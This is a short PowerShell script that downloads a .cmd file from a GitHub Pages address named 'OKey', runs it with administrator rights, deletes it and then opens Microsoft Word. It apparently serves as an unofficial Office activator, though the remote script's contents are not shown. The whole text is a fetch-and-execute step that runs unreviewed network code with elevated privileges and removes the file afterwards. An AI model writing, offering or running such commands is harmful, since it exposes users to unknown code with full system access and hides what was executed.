$url = 'https://qubacomputers.github.io/Okey/OKey.cmd'
$f = "$env:TEMP\i.cmd"
Invoke-WebRequest $url -OutFile $f
Start-Process cmd -ArgumentList "/c `"$f`"" -Verb RunAs -Wait
Remove-Item $f   
Start-Process winword
